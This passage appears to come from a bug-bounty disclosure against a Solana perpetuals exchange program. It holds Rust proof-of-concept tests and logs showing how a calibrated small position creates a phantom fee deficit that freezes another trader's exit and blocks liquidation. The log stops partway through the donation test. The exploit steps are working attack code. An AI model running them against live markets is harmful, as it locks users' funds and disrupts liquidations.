        .mint_or_transfer_to_user("USDH", Deployment::DEFAULT_USER, short_seed)
        .await?;
    let (rpc, deposit) = user
        .create_deposit(store, market_token)
        .long_token(long_seed, None, None)
        .short_token(short_seed, None, None)
        .build_with_address()
        .await?;
    rpc.send_without_preflight().await?;

    let now = now_unix();
    let expires_at = now + 86_400;
    let feth_feed = init_and_post_feed(
        keeper,
        store,
        verifier,
        access_controller,
        feth,
        ETH_CHAINLINK_FEED_ID,
        base_index,
        FETH_ENTRY_PRICE_1E18,
        now,
        expires_at,
    )
    .await?;
    let usdh_feed = init_and_post_feed(
        keeper,
        store,
        verifier,
        access_controller,
        usdh,
        USDT_CHAINLINK_FEED_ID,
        base_index + 1,
        USDH_PRICE_1E18,
        now,
        expires_at,
    )
    .await?;
    let mut map: HashMap<Pubkey, Pubkey> = HashMap::new();
    map.insert(Pubkey::new_from_array(ETH_CHAINLINK_FEED_ID), feth_feed);
    map.insert(Pubkey::new_from_array(USDT_CHAINLINK_FEED_ID), usdh_feed);
    let mut ed = keeper.execute_deposit(store, oracle, &deposit, false);
    ed.process_feeds(PriceProviderKind::ChainlinkDataStreams, map)?;
    ed.build()
        .await?
        .build()?
        .send_all(false)
        .await
        .map_err(|(_, e)| e)?;
    Ok(())
}

// ===========================================================================
// Test 1: Direct SPL vault donation cannot repair `state.other.*_token_balance`
// ===========================================================================
#[tokio::test]
async fn c06da2_spl_donation_cannot_repair_internal_counter() -> eyre::Result<()> {
    let deployment = current_deployment().await?;
    let _guard = deployment.use_accounts().await?;
    let span = tracing::info_span!("c06da2_donation");
    let _enter = span.enter();

    let keeper = deployment.user_client(Deployment::DEFAULT_KEEPER)?;
    let store = &deployment.store;
    let market_token = deployment
        .market_token("fETH", "fETH", "USDH")
        .expect("fETH/fETH/USDH market token must exist");
    let feth = deployment.token("fETH").expect("fETH must exist");

    let amount = 1_000_000u64;
    deployment
        .mint_or_transfer_to_user("fETH", Deployment::DEFAULT_KEEPER, amount * 2)
        .await?;
    let source = get_associated_token_address(&keeper.payer(), &feth.address);
    let vault = keeper.find_market_vault_address(store, &feth.address);

    let read_counter = |label: &'static str| {
        let keeper = &keeper;
        async move {
            let m = keeper.market_by_token(store, market_token).await?;
            let counter = m.state.other.long_token_balance;
            let v = keeper
                .account::<TokenAccount>(&vault)
                .await?
                .map(|a| a.amount)
                .unwrap_or(0);
            tracing::info!(label, internal_counter = counter, vault_balance = v, "STATE");
            Ok::<(u64, u64), eyre::Error>((counter, v))
        }
    };

    let (counter_0, vault_0) = read_counter("before donation").await?;

    // Direct SPL transfer straight into the shared market vault.
    {
        use anchor_spl::token::{spl_token::instruction, ID};
        let ix = instruction::transfer(&ID, &source, &vault, &keeper.payer(), &[], amount)?;
        let sig = keeper
            .store_transaction()
            .pre_instruction(ix, true)
            .send_without_preflight()
            .await
            .map_err(|e| eyre::eyre!("donation transfer failed: {e}"))?;
        tracing::info!(%sig, amount, "donated tokens directly into the market vault");
    }

    let (counter_1, vault_1) = read_counter("after SPL donation").await?;
    assert_eq!(
        vault_1,
        vault_0 + amount,
        "the SPL donation physically increased the vault balance"
    );
    assert_eq!(
        counter_1, counter_0,
        "the internal counter that validate_market_balances reads is UNCHANGED by a direct SPL donation"
    );

    // Keeper-only `market_transfer_in`: the ONLY path that moves the counter.
    let sig = keeper
        .fund_market(store, market_token, &source, amount, Some(&feth.address))
        .await?
        .send()
        .await?;
    tracing::info!(%sig, amount, "keeper executed market_transfer_in");

    let (counter_2, vault_2) = read_counter("after keeper market_transfer_in").await?;
    assert_eq!(
        counter_2,
        counter_1 + amount,
        "only the keeper-only market_transfer_in credits the internal counter"
    );
    assert_eq!(
        vault_2,
        vault_1 + amount,
        "vault also rose by the keeper deposit"
    );

    tracing::info!(
        "c06da2 donation test confirmed: {} SPL donation left internal counter at {} \
         (vault={}); only keeper market_transfer_in moved counter to {}.",
        amount,
        counter_1,
        vault_1,
        counter_2
    );

    Ok(())
}

// ===========================================================================
// Test 2: Realistic, zero-cheat 2-position cascade — committed phantom fee
// credit freezes an independent solvent trader's position exit until keeper
// intervention (`market_transfer_in`).
// ===========================================================================
#[tokio::test]
async fn c06da2_committed_phantom_credit_freezes_solvent_position() -> eyre::Result<()> {
    let deployment = current_deployment().await?;
    let _guard = deployment.use_accounts().await?;
    let span = tracing::info_span!("c06da2_cascade");
    let _enter = span.enter();

    let user_a = deployment.user_client(Deployment::DEFAULT_USER)?;
    let user_b = deployment.user_client(Deployment::USER_1)?;
    let keeper = deployment.user_client(Deployment::DEFAULT_KEEPER)?;
    let store = &deployment.store;
    let oracle = &deployment.oracle();
    let verifier = &deployment.chainlink_verifier_program;
    let access_controller = &deployment.chainlink_access_controller;

    let market_token = deployment
        .market_token("fETH", "fETH", "USDH")
        .expect("fETH/fETH/USDH market token must exist");
    let feth = deployment.token("fETH").expect("fETH must exist");
    let usdh = deployment.token("USDH").expect("USDH must exist");
    let usdh_vault = keeper.find_market_vault_address(store, &usdh.address);

    // Realistic mainnet-parity fees ONLY (no LiquidationFeeFactor or MCFL overrides).
    configure_mainnet_parity_fees(&keeper, store, market_token).await?;
    ensure_liquidity_seeded(
        &deployment,
        &user_a,
        &keeper,
        store,
        oracle,
        verifier,
        access_controller,
        market_token,
        &feth.address,
        &usdh.address,
        &usdh_vault,
        200,
    )
    .await?;

    let s0 = snap_short_side(&keeper, store, market_token, &usdh_vault).await?;
    tracing::info!(
        primary_short = s0.primary_short,
        swap_impact_short = s0.swap_impact_short,
        claimable_fee_short = s0.claimable_fee_short,
        expected_min_short = s0.expected_min_short,
        collateral_sum_short = s0.collateral_sum_short,
        counter_short = s0.counter_short,
        vault_balance = s0.vault_balance,
        "STEP 0: initial zero-slack short-side state"
    );
    assert_eq!(
        s0.counter_short as u128,
        s0.total_liabilities(),
        "market must start at literal zero slack on short (USDH) side"
    );

    let size_usd: u128 = 10 * MARKET_USD_UNIT; // $10.00 position size

    // ---- Step 1 (Solvent Position B): USER_1 opens Long ($100 USDH col, $10 size) ----
    let col_b: u64 = 100_000_000; // $100.00 USDH (6 dec)
    deployment
        .mint_or_transfer_to_user("USDH", Deployment::USER_1, col_b)
        .await?;
    let (rpc, order_b_open, pos_b) = user_b
        .market_increase(store, market_token, false, col_b, true, size_usd)
        .build_with_addresses()
        .await?;
    let pos_b = pos_b.expect("position B address");
    rpc.send_without_preflight().await?;
    execute_order_offline(
        &deployment,
        &keeper,
        store,
        oracle,
        verifier,
        access_controller,
        &feth.address,
        &usdh.address,
        &order_b_open,
        FETH_ENTRY_PRICE_1E18,
        202,
    )
    .await?;
    let pos_b_state = keeper.position(&pos_b).await?;
    tracing::info!(
        %pos_b,
        collateral = pos_b_state.state.collateral_amount,
        size_in_usd = pos_b_state.state.size_in_usd,
        size_in_tokens = pos_b_state.state.size_in_tokens,
        "STEP 1: USER_1 opened solvent Position B ($100 col, $10 size)"
    );

    // ---- Step 2 (Calibrated Position A): DEFAULT_USER opens Long ($1.05 USDH col, $10 size) ----
    let col_a: u64 = 1_050_000; // $1.05 USDH (6 dec); passes $1.00 min_collateral after 0.05% open fee + 0.20% liq fee buffer
    deployment
        .mint_or_transfer_to_user("USDH", Deployment::DEFAULT_USER, col_a)
        .await?;
    let (rpc, order_a_open, pos_a) = user_a
        .market_increase(store, market_token, false, col_a, true, size_usd)
        .build_with_addresses()
        .await?;
    let pos_a = pos_a.expect("position A address");
    rpc.send_without_preflight().await?;
    execute_order_offline(
        &deployment,
        &keeper,
        store,
        oracle,
        verifier,
        access_controller,
        &feth.address,
        &usdh.address,
        &order_a_open,
        FETH_ENTRY_PRICE_1E18,
        204,
    )
    .await?;
    let pos_a_state = keeper.position(&pos_a).await?;
    tracing::info!(
        %pos_a,
        collateral = pos_a_state.state.collateral_amount,
        size_in_usd = pos_a_state.state.size_in_usd,
        size_in_tokens = pos_a_state.state.size_in_tokens,
        "STEP 2: DEFAULT_USER opened Position A ($1.05 col, $10 size)"
    );

    // Compute natural ~10% fETH price drop so that after negative PnL,
    // Position A's remaining collateral is ~4,500 raw USDH — strictly below the
    // 0.05% ($0.005 = 5,000 raw USDH) close fee by ~500 raw USDH
    // (0 < delta < feth_p / usdh_p ≈ 1,350), triggering floor-to-zero.
    // Market price scale for 6-decimal token = 10^(20 - 6) = 10^14.
    let target_rem_col: u128 = 4_500;
    let target_loss_usdh: u128 = pos_a_state.state.collateral_amount - target_rem_col;
    let target_pos_val_usd: u128 = pos_a_state.state.size_in_usd - target_loss_usdh * 100_000_000_000_000;
    let target_feth_p_1e14: u128 = target_pos_val_usd / pos_a_state.state.size_in_tokens;
    let feth_exit_price_1e18: u128 = target_feth_p_1e14 * 10_000;
    tracing::info!(
        feth_entry_price_1e18 = FETH_ENTRY_PRICE_1E18,
        feth_exit_price_1e18,
        target_loss_usdh,
        target_rem_col,
        "STEP 3: natural ~10% fETH drop calibrated for floor-to-zero window"
    );

    // ---- Step 3: Position A full market_decrease SUCCEEDS & commits phantom deficit ----
    let (rpc, order_a_close) = user_a
        .market_decrease(store, market_token, false, 0, true, size_usd)
        .build_with_address()
        .await?;
    rpc.send_without_preflight().await?;
    execute_order_offline(
        &deployment,
        &keeper,
        store,
        oracle,
        verifier,
        access_controller,
        &feth.address,
        &usdh.address,
        &order_a_close,
        feth_exit_price_1e18,
        206,
    )
    .await?;

    let s_after_a = snap_short_side(&keeper, store, market_token, &usdh_vault).await?;
    let committed_deficit = s_after_a.deficit();
    tracing::info!(
        ?s_after_a,
        total_liabilities = s_after_a.total_liabilities(),
        committed_deficit,
        "STEP 3 COMMITTED: Position A close succeeded on-chain (masked by USER_1 collateral); strict conservation broken"
    );
    assert!(
        committed_deficit > 0,
        "strict conservation must be broken: expected_min_short + collateral_sum_short > counter_short, got deficit=0 ({s_after_a:?})"
    );
    assert!(
        committed_deficit < (feth_exit_price_1e18 / USDH_PRICE_1E18),
        "committed deficit ({committed_deficit}) must be strictly inside the floor-to-zero window"
    );

    // ---- Step 4: Solvent USER_1 submits normal full market_decrease -> REVERTS InvalidTokenBalance ----
    let (rpc, order_b_close) = user_b
        .market_decrease(store, market_token, false, 0, true, size_usd)
        .build_with_address()
        .await?;
    rpc.send_without_preflight().await?;

    let step4_res = execute_order_offline(
        &deployment,
        &keeper,
        store,
        oracle,
        verifier,
        access_controller,
        &feth.address,
        &usdh.address,
        &order_b_close,
        feth_exit_price_1e18,
        208,
    )
    .await;
    let step4_err = step4_res.expect_err("Step 4: USER_1 solvent exit MUST revert with InvalidTokenBalance");
    tracing::info!(error = %format!("{step4_err:?}"), "STEP 4 FROZEN: USER_1 solvent full close reverted");
    assert_invalid_token_balance(&step4_err, "Step 4 (USER_1 solvent exit)");

    // ---- Step 5: Direct SPL donation of 1,000,000 USDH fails to unfreeze USER_1 ----
    let donation_amount: u64 = 1_000_000;
    deployment
        .mint_or_transfer_to_user("USDH", Deployment::DEFAULT_USER, donation_amount)
        .await?;
    let user_a_usdh_ata = get_associated_token_address(&user_a.payer(), &usdh.address);
    {
        use anchor_spl::token::{spl_token::instruction, ID};
        let ix = instruction::transfer(
            &ID,
            &user_a_usdh_ata,
            &usdh_vault,
            &user_a.payer(),
            &[],
            donation_amount,
        )?;
        let sig = user_a
            .store_transaction()
            .pre_instruction(ix, true)
            .send_without_preflight()
            .await
            .map_err(|e| eyre::eyre!("SPL donation failed: {e}"))?;
        tracing::info!(%sig, donation_amount, "STEP 5: donated 1,000,000 USDH directly to market vault");
    }

    let s_after_donation = snap_short_side(&keeper, store, market_token, &usdh_vault).await?;
    tracing::info!(?s_after_donation, "STEP 5 STATE after direct SPL donation");
    assert_eq!(
        s_after_donation.vault_balance,
        s_after_a.vault_balance + donation_amount,
        "vault balance must increase by direct SPL donation"
    );
    assert_eq!(
        s_after_donation.counter_short, s_after_a.counter_short,
        "internal short_token_balance counter MUST remain unchanged after direct SPL donation"
    );

    let step5_res = execute_order_offline(
        &deployment,
        &keeper,
        store,
        oracle,
        verifier,
        access_controller,
        &feth.address,
        &usdh.address,
        &order_b_close,
        feth_exit_price_1e18,
        210,
    )
    .await;
    let step5_err = step5_res.expect_err("Step 5: USER_1 solvent exit MUST STILL revert after SPL donation");
    tracing::info!(error = %format!("{step5_err:?}"), "STEP 5 STILL FROZEN: SPL donation did not clear InvalidTokenBalance");
    assert_invalid_token_balance(&step5_err, "Step 5 (after SPL donation)");

    // ---- Step 6: Privileged MARKET_KEEPER calls market_transfer_in -> USER_1 unfreezes & exits ----
    let topup_amount = committed_deficit as u64;
    deployment
        .mint_or_transfer_to_user("USDH", Deployment::DEFAULT_KEEPER, topup_amount)
        .await?;
    let keeper_usdh_ata = get_associated_token_address(&keeper.payer(), &usdh.address);
    let sig = keeper
        .fund_market(
            store,
            market_token,
            &keeper_usdh_ata,
            topup_amount,
            Some(&usdh.address),
        )
        .await?
        .send()
        .await?;
    tracing::info!(%sig, topup_amount, "STEP 6: MARKET_KEEPER executed market_transfer_in for exact deficit");

    let user_b_usdh_ata = get_associated_token_address(&user_b.payer(), &usdh.address);
    let user_b_usdh_before = keeper
        .account::<TokenAccount>(&user_b_usdh_ata)
        .await?
        .map(|a| a.amount)
        .unwrap_or(0);

    execute_order_offline(
        &deployment,
        &keeper,
        store,
        oracle,
        verifier,
        access_controller,
        &feth.address,
        &usdh.address,
        &order_b_close,
        feth_exit_price_1e18,
        212,
    )
    .await?;

    let user_b_usdh_after = keeper
        .account::<TokenAccount>(&user_b_usdh_ata)
        .await?
        .map(|a| a.amount)
        .unwrap_or(0);
    let returned_to_user_b = user_b_usdh_after - user_b_usdh_before;
    let s_final = snap_short_side(&keeper, store, market_token, &usdh_vault).await?;
    tracing::info!(
        user_b_usdh_before,
        user_b_usdh_after,
        returned_to_user_b,
        ?s_final,
        "STEP 6 RECOVERED: USER_1 solvent exit succeeded ONLY after keeper market_transfer_in"
    );
    assert!(
        returned_to_user_b > 90_000_000,
        "USER_1 must receive their solvent collateral back (> $90 USDH), got {returned_to_user_b}"
    );
    assert_eq!(
        s_final.deficit(),
        0,
        "short-side deficit must be 0 after exact keeper top-up and USER_1 exit"
    );

    Ok(())
}

// ===========================================================================
// Test 3: Realistic sole-position liquidation (col_other == 0) with 0.05%
// order fees, default 0.20% liquidation fee, default 0.50% MCFL, and a
// natural ~9.8% price drop reverts with `InvalidTokenBalance` (`0x1776`).
// ===========================================================================
#[tokio::test]
async fn c06da2_sole_position_liquidation_reverts_invalid_token_balance() -> eyre::Result<()> {
    let deployment = current_deployment().await?;
    let _guard = deployment.use_accounts().await?;
    let span = tracing::info_span!("c06da2_sole_liq");
    let _enter = span.enter();

    let user = deployment.user_client(Deployment::DEFAULT_USER)?;
    let keeper = deployment.user_client(Deployment::DEFAULT_KEEPER)?;
    let store = &deployment.store;
    let oracle = &deployment.oracle();
    let verifier = &deployment.chainlink_verifier_program;
    let access_controller = &deployment.chainlink_access_controller;

    let market_token = deployment
        .market_token("fETH", "fETH", "USDH")
        .expect("fETH/fETH/USDH market token must exist");
    let feth = deployment.token("fETH").expect("fETH must exist");
    let usdh = deployment.token("USDH").expect("USDH must exist");
    let usdh_vault = keeper.find_market_vault_address(store, &usdh.address);

    // Realistic mainnet-parity fees ONLY (default LiquidationFeeFactor = 0.20%,
    // default MinCollateralFactorForLiquidation = 0.50%).
    configure_mainnet_parity_fees(&keeper, store, market_token).await?;
    ensure_liquidity_seeded(
        &deployment,
        &user,
        &keeper,
        store,
        oracle,
        verifier,
        access_controller,
        market_token,
        &feth.address,
        &usdh.address,
        &usdh_vault,
        300,
    )
    .await?;

    let s0 = snap_short_side(&keeper, store, market_token, &usdh_vault).await?;
    tracing::info!(?s0, "SOLE-LIQ STEP 0: zero-slack short-side state with col_other == 0");
    assert_eq!(s0.collateral_sum_short, 0, "no other position should hold USDH collateral");
    assert_eq!(
        s0.counter_short as u128,
        s0.expected_min_short,
        "market must have literal zero slack on short (USDH) side"
    );

    let size_usd: u128 = 10 * MARKET_USD_UNIT; // $10.00
    let col_a: u64 = 1_050_000; // $1.05 USDH
    deployment
        .mint_or_transfer_to_user("USDH", Deployment::DEFAULT_USER, col_a)
        .await?;
    let (rpc, order_open, pos_a) = user
        .market_increase(store, market_token, false, col_a, true, size_usd)
        .build_with_addresses()
        .await?;
    let pos_a = pos_a.expect("sole position address");
    rpc.send_without_preflight().await?;
    execute_order_offline(
        &deployment,
        &keeper,
        store,
        oracle,
        verifier,
        access_controller,
        &feth.address,
        &usdh.address,
        &order_open,
        FETH_ENTRY_PRICE_1E18,
        302,
    )
    .await?;

    let pos_state = keeper.position(&pos_a).await?;
    tracing::info!(
        %pos_a,
        collateral = pos_state.state.collateral_amount,
        size_in_usd = pos_state.state.size_in_usd,
        size_in_tokens = pos_state.state.size_in_tokens,
        "SOLE-LIQ STEP 1: opened sole Long position ($1.05 col, $10 size)"
    );

    // Under default LiquidationFeeFactor (0.20% = 20,000 raw USDH) + 0.05%
    // order fee (5,000 raw USDH), total close+liquidation fee is ~25,000 raw
    // USDH. Calibrate a natural ~9.8% fETH drop so remaining collateral after
    // negative PnL is ~24,500 raw USDH:
    //   - Strictly below default MCFL (0.50% * $10 = $0.05 = 50,000 raw USDH)
    //     and default MinCollateralValue ($1.00) -> naturally liquidatable.
    //   - Strictly below the ~25,000 fee by ~500 raw USDH -> floors to 0 in
    //     secondary token (fETH ≈ $1,353), minting +delta phantom liability.
    //   - Because col_other == 0, `validate_market_balances` reverts the
    //     liquidation itself with `InvalidTokenBalance` (`0x1776`).
    let target_rem_col: u128 = 24_500;
    let target_loss_usdh: u128 = pos_state.state.collateral_amount - target_rem_col;
    let target_pos_val_usd: u128 =
        pos_state.state.size_in_usd - target_loss_usdh * 100_000_000_000_000;
    let target_feth_p_1e14: u128 = target_pos_val_usd / pos_state.state.size_in_tokens;
    let feth_liq_price_1e18: u128 = target_feth_p_1e14 * 10_000;
    tracing::info!(
        feth_entry_price_1e18 = FETH_ENTRY_PRICE_1E18,
        feth_liq_price_1e18,
        target_loss_usdh,
        target_rem_col,
        "SOLE-LIQ STEP 2: natural ~9.8% fETH drop calibrated for liquidation floor-to-zero"
    );

    let liq_res = liquidate_offline(
        &deployment,
        &keeper,
        oracle,
        store,
        verifier,
        access_controller,
        &feth.address,
        &usdh.address,
        &pos_a,
        feth_liq_price_1e18,
        304,
    )
    .await;
    let liq_err = liq_res.expect_err(
        "sole-position PositionCut(Liquidate) MUST revert with InvalidTokenBalance",
    );
    tracing::info!(
        error = %format!("{liq_err:?}"),
        "SOLE-LIQ CONFIRMED: PositionCut(Liquidate) reverted with InvalidTokenBalance (0x1776)"
    );
    assert_invalid_token_balance(&liq_err, "sole-position PositionCut(Liquidate)");

    Ok(())
}
```

---

## 7. Runtime Log (`poc_logs/c06da2.log` — Compiler Warnings & Duplicate Error-Chain Repeats Stripped)

*(Full unedited 6,384-line capture is committed at `poc_logs/c06da2.log` on `devin/gmtrade-poc-runtime`. Below is the verbatim runtime output with compiler warnings, setup boilerplate, and duplicate `eyre` / `bundle_builder` error-chain repeats collapsed to fit Immunefi's 65,536-character PoC field limit.)*

```text
    Finished `test` profile [unoptimized + debuginfo] target(s) in 3.43s
     Running anchor.rs (target/debug/build/gmsol-tests/f7b23d1c1b2a827e/out/anchor-f7b23d1c1b2a827e)

running 3 tests
test anchor_test::poc_c06da2::c06da2_committed_phantom_credit_freezes_solvent_position ...
  [... 87 anchor::anchor_test::setup lines omitted ...]
2026-12-09T16:17:02.533664Z  INFO c06da2_cascade: anchor::anchor_test::poc_c06da2: STEP 0: initial zero-slack short-side state primary_short=150000000000 swap_impact_short=0 claimable_fee_short=0 expected_min_short=150000000000 collateral_sum_short=0 counter_short=150000000000 vault_balance=150000000000
  [... 1 anchor::anchor_test::setup lines omitted ...]
2026-12-09T16:17:06.086515Z  INFO c06da2_cascade: anchor::anchor_test::poc_c06da2: STEP 1: USER_1 opened solvent Position B ($100 col, $10 size) pos_b=46pW7zCLYrGTSHm9wzZudSXoo5CWu4esREbAjY3DFFvt collateral=99995000 size_in_usd=1000000000000000000000 size_in_tokens=6665
  [... 1 anchor::anchor_test::setup lines omitted ...]
2026-12-09T16:17:09.640101Z  INFO c06da2_cascade: anchor::anchor_test::poc_c06da2: STEP 2: DEFAULT_USER opened Position A ($1.05 col, $10 size) pos_a=7XU4FPP2gPpkLbaxFFo3S3oHt5FSDjk1Nh6v8EHjsYsz collateral=1045000 size_in_usd=1000000000000000000000 size_in_tokens=6665
2026-12-09T16:17:09.640171Z  INFO c06da2_cascade: anchor::anchor_test::poc_c06da2: STEP 3: natural ~10% fETH drop calibrated for floor-to-zero window feth_entry_price_1e18=1500000000000000000000 feth_exit_price_1e18=1344261065266316570000 target_loss_usdh=1040500 target_rem_col=4500
2026-12-09T16:17:12.689983Z  INFO c06da2_cascade: anchor::anchor_test::poc_c06da2: STEP 3 COMMITTED: Position A close succeeded on-chain (masked by USER_1 collateral); strict conservation broken s_after_a=ShortSideSnapshot { primary_short: 150001049951, swap_impact_short: 0, claimable_fee_short: 5550, expected_min_short: 150001055501, collateral_sum_short: 99995000, counter_short: 150101050000, vault_balance: 150101050000 } total_liabilities=150101050501 committed_deficit=501
  [... 64 duplicate gmsol_solana_utils::bundle_builder simulation lines omitted (exact error printed below) ...]
2026-12-09T16:17:15.234715Z  INFO c06da2_cascade: anchor::anchor_test::poc_c06da2: STEP 4 FROZEN: USER_1 solvent full close reverted error=client: RPC response error -32002: Transaction simulation failed: Error processing Instruction 6: custom program error: 0x1776; 62 log messages:
  [... 50 prior ComputeBudget/oracle/AToken/buffer instruction lines omitted ...]
  Program Gmso1uvJnLbawvw7yezdfCDcPydwW2s2iqG3w6MDucLo invoke [1]
  Program log: Instruction: ExecuteDecreaseOrderV2
  Program log: [Order] apply a 0 order fee discount (factor) for this non-referred rank 0 user
  Program log: [Pre-execute] borrowing state updated
  Program log: [Pre-execute] funding state updated
  Program Gmso1uvJnLbawvw7yezdfCDcPydwW2s2iqG3w6MDucLo invoke [2]
  Program Gmso1uvJnLbawvw7yezdfCDcPydwW2s2iqG3w6MDucLo consumed 2391 of 500481 compute units
  Program Gmso1uvJnLbawvw7yezdfCDcPydwW2s2iqG3w6MDucLo success
  Program log: A model error occurred. Error Message: invalid token balance: Less than expected min token balance excluding collateral amount, expected=150002101002, balance=150002100501
  Program log: AnchorError occurred. Error Code: Model. Error Number: 6006. Error Message: model.
  Program Gmso1uvJnLbawvw7yezdfCDcPydwW2s2iqG3w6MDucLo consumed 134611 of 600379 compute units
  Program Gmso1uvJnLbawvw7yezdfCDcPydwW2s2iqG3w6MDucLo failed: custom program error: 0x1776
  [... 132 duplicate eyre `Caused by:` stack frames omitted ...]
  [... 1 anchor::anchor_test::setup lines omitted ...]
2026-12-09T16:17:16.246657Z  INFO c06da2_cascade: anchor::anchor_test::poc_c06da2: STEP 5: donated 1,000,000 USDH directly to market vault sig=3xgdB27xwxoNZAuX8yr2DuMjEwp1GPBcJMCfxRXCYsEeASwjT8j7T29J6zC2rf9Lb5LTupzmg7iTSj88XN89skgu donation_amount=1000000
2026-12-09T16:17:16.249016Z  INFO c06da2_cascade: anchor::anchor_test::poc_c06da2: STEP 5 STATE after direct SPL donation s_after_donation=ShortSideSnapshot { primary_short: 150001049951, swap_impact_short: 0, claimable_fee_short: 5550, expected_min_short: 150001055501, collateral_sum_short: 99995000, counter_short: 150101050000, vault_balance: 150102050000 }
  [... 64 duplicate gmsol_solana_utils::bundle_builder simulation lines omitted (exact error printed below) ...]
2026-12-09T16:17:18.281614Z  INFO c06da2_cascade: anchor::anchor_test::poc_c06da2: STEP 5 STILL FROZEN: SPL donation did not clear InvalidTokenBalance error=client: RPC response error -32002: Transaction simulation failed: Error processing Instruction 6: custom program error: 0x1776; 62 log messages:
  [... 50 prior ComputeBudget/oracle/AToken/buffer instruction lines omitted ...]
  Program Gmso1uvJnLbawvw7yezdfCDcPydwW2s2iqG3w6MDucLo invoke [1]
  Program log: Instruction: ExecuteDecreaseOrderV2
  Program log: [Order] apply a 0 order fee discount (factor) for this non-referred rank 0 user
  Program log: [Pre-execute] borrowing state updated
  Program log: [Pre-execute] funding state updated
  Program Gmso1uvJnLbawvw7yezdfCDcPydwW2s2iqG3w6MDucLo invoke [2]
  Program Gmso1uvJnLbawvw7yezdfCDcPydwW2s2iqG3w6MDucLo consumed 2391 of 500481 compute units
  Program Gmso1uvJnLbawvw7yezdfCDcPydwW2s2iqG3w6MDucLo success
  Program log: A model error occurred. Error Message: invalid token balance: Less than expected min token balance excluding collateral amount, expected=150002101002, balance=150002100501
  Program log: AnchorError occurred. Error Code: Model. Error Number: 6006. Error Message: model.
  Program Gmso1uvJnLbawvw7yezdfCDcPydwW2s2iqG3w6MDucLo consumed 134610 of 600379 compute units
  Program Gmso1uvJnLbawvw7yezdfCDcPydwW2s2iqG3w6MDucLo failed: custom program error: 0x1776
  [... 132 duplicate eyre `Caused by:` stack frames omitted ...]
  [... 1 anchor::anchor_test::setup lines omitted ...]
2026-12-09T16:17:19.292478Z  INFO c06da2_cascade: anchor::anchor_test::poc_c06da2: STEP 6: MARKET_KEEPER executed market_transfer_in for exact deficit sig=5UG3izXuy9EMK9vV6QeP91PmE8wd1zjboBYPG2qTPv3nyj2xuA4BhJXzpLvpLWwhAyz8A45LgzMrdUW4B13VEkXc topup_amount=501
2026-12-09T16:17:21.828855Z  INFO c06da2_cascade: anchor::anchor_test::poc_c06da2: STEP 6 RECOVERED: USER_1 solvent exit succeeded ONLY after keeper market_transfer_in user_b_usdh_before=0 user_b_usdh_after=98949499 returned_to_user_b=98949499 s_final=ShortSideSnapshot { primary_short: 150002093602, swap_impact_short: 0, claimable_fee_short: 7400, expected_min_short: 150002101002, collateral_sum_short: 0, counter_short: 150002101002, vault_balance: 150003101002 }
ok
test anchor_test::poc_c06da2::c06da2_sole_position_liquidation_reverts_invalid_token_balance ... 2026-12-09T16:17:23.346425Z  INFO c06da2_sole_liq: anchor::anchor_test::poc_c06da2: SOLE-LIQ STEP 0: zero-slack short-side state with col_other == 0 s0=ShortSideSnapshot { primary_short: 150002093602, swap_impact_short: 0, claimable_fee_short: 7400, expected_min_short: 150002101002, collateral_sum_short: 0, counter_short: 150002101002, vault_balance: 150003101002 }
  [... 1 anchor::anchor_test::setup lines omitted ...]
2026-12-09T16:17:26.896864Z  INFO c06da2_sole_liq: anchor::anchor_test::poc_c06da2: SOLE-LIQ STEP 1: opened sole Long position ($1.05 col, $10 size) pos_a=7XU4FPP2gPpkLbaxFFo3S3oHt5FSDjk1Nh6v8EHjsYsz collateral=1045000 size_in_usd=1000000000000000000000 size_in_tokens=6665
2026-12-09T16:17:26.896937Z  INFO c06da2_sole_liq: anchor::anchor_test::poc_c06da2: SOLE-LIQ STEP 2: natural ~9.8% fETH drop calibrated for liquidation floor-to-zero feth_entry_price_1e18=1500000000000000000000 feth_liq_price_1e18=1347261815453863460000 target_loss_usdh=1020500 target_rem_col=24500
  [... 117 duplicate gmsol_solana_utils::bundle_builder simulation lines omitted (exact error printed below) ...]
2026-12-09T16:17:28.928649Z  INFO c06da2_sole_liq: anchor::anchor_test::poc_c06da2: SOLE-LIQ CONFIRMED: PositionCut(Liquidate) reverted with InvalidTokenBalance (0x1776) error=client: RPC response error -32002: Transaction simulation failed: Error processing Instruction 9: custom program error: 0x1776; 115 log messages:
  [... 96 prior ComputeBudget/oracle/AToken/buffer instruction lines omitted ...]
  Program Gmso1uvJnLbawvw7yezdfCDcPydwW2s2iqG3w6MDucLo invoke [1]
  Program log: Instruction: Liquidate
  Program 11111111111111111111111111111111 invoke [2]
  Program 11111111111111111111111111111111 success
  Program 11111111111111111111111111111111 invoke [2]
  Program 11111111111111111111111111111111 success
  Program Gmso1uvJnLbawvw7yezdfCDcPydwW2s2iqG3w6MDucLo invoke [2]
  Program Gmso1uvJnLbawvw7yezdfCDcPydwW2s2iqG3w6MDucLo consumed 2391 of 1181296 compute units
  Program Gmso1uvJnLbawvw7yezdfCDcPydwW2s2iqG3w6MDucLo success
  Program log: [Order] apply a 0 order fee discount (factor) for this non-referred rank 0 user
  Program log: [Pre-execute] borrowing state updated
  Program log: [Pre-execute] funding state updated
  Program Gmso1uvJnLbawvw7yezdfCDcPydwW2s2iqG3w6MDucLo invoke [2]
  Program Gmso1uvJnLbawvw7yezdfCDcPydwW2s2iqG3w6MDucLo consumed 2391 of 1159211 compute units
  Program Gmso1uvJnLbawvw7yezdfCDcPydwW2s2iqG3w6MDucLo success
  Program log: A model error occurred. Error Message: invalid token balance: Less than expected min token balance excluding collateral amount, expected=150003151503, balance=150003151002
  Program log: AnchorError occurred. Error Code: Model. Error Number: 6006. Error Message: model.
  Program Gmso1uvJnLbawvw7yezdfCDcPydwW2s2iqG3w6MDucLo consumed 162358 of 1268951 compute units
  Program Gmso1uvJnLbawvw7yezdfCDcPydwW2s2iqG3w6MDucLo failed: custom program error: 0x1776
  [... 238 duplicate eyre `Caused by:` stack frames omitted ...]
ok
test anchor_test::poc_c06da2::c06da2_spl_donation_cannot_repair_internal_counter ...
  [... 1 anchor::anchor_test::setup lines omitted ...]
2026-12-09T16:17:29.436355Z  INFO c06da2_donation: anchor::anchor_test::poc_c06da2: STATE label="before donation" internal_counter=100000000 vault_balance=100000000
2026-12-09T16:17:29.940532Z  INFO c06da2_donation: anchor::anchor_test::poc_c06da2: donated tokens directly into the market vault sig=yQBXuf51eUZwtLxYEYCkpqkZBNsD4cz3hsPff9uKrpQQuPbrLbxnb7Yb4PsYxzmoiC9619s52pN3zdX1Eou77uw amount=1000000
2026-12-09T16:17:29.942899Z  INFO c06da2_donation: anchor::anchor_test::poc_c06da2: STATE label="after SPL donation" internal_counter=100000000 vault_balance=101000000
